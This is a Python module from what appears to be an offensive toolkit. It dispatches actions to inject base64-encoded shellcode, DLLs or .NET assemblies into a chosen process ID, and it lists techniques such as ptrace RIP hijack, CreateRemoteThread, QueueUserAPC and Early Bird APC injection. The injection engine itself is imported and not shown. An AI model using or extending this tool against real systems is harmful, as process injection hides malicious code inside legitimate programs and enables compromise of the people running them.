"""
Injector Module — Multi-technique code injection, Reflective DLL, .NET Assembly.

Actions:
  - inject: inject shellcode/DLL/assembly into target PID
  - list_techniques: show available techniques for current platform
  - check_env: check environment support for techniques
  - suggest: suggest best technique for target
"""
import asyncio
from typing import Any, Dict

try:
    from ._shared import ok, fail
except ImportError:
    from _shared import ok, fail
from .inject_engine import InjectorManager, InjectionResult


async def run(params: Dict[str, Any] = None) -> Dict[str, Any]:
    params = params or {}
    action = str(params.get("action", "list_techniques")).lower()

    mgr = InjectorManager()

    if action == "inject":
        pid = params.get("pid")
        payload_b64 = params.get("payload_b64")
        payload_type = params.get("payload_type", "shellcode")
        technique = params.get("technique", "auto")

        if not pid or not payload_b64:
            return fail("pid and payload_b64 required")

        try:
            pid = int(pid)
        except (TypeError, ValueError):
            return fail("pid must be integer")

        result = await mgr.inject(pid, payload_b64, payload_type, technique)
        return ok(**result.to_dict())

    elif action == "list":
        return {"success": True, "techniques": {"linux": [{"name": "ptrace", "description": "ptrace attach + mmap + RIP hijack", "requires": "ptrace_scope=0"}], "windows": [{"name": "createremotethread", "description": "CreateRemoteThread injection"}, {"name": "queueuserapc", "description": "QueueUserAPC injection"}, {"name": "earlybird", "description": "Early Bird APC injection"}]}}
    if action == "list_techniques":
        return ok(techniques=mgr.list_techniques())

    elif action == "check_env":
        return ok(environment=mgr.check_environment())

    elif action == "suggest":
        pid = params.get("pid", 0)
        target_platform = params.get("target_platform")
        tech = mgr.suggest_technique(pid, target_platform)
        return ok(suggested=tech)

    return fail(f"Unknown action: {action}")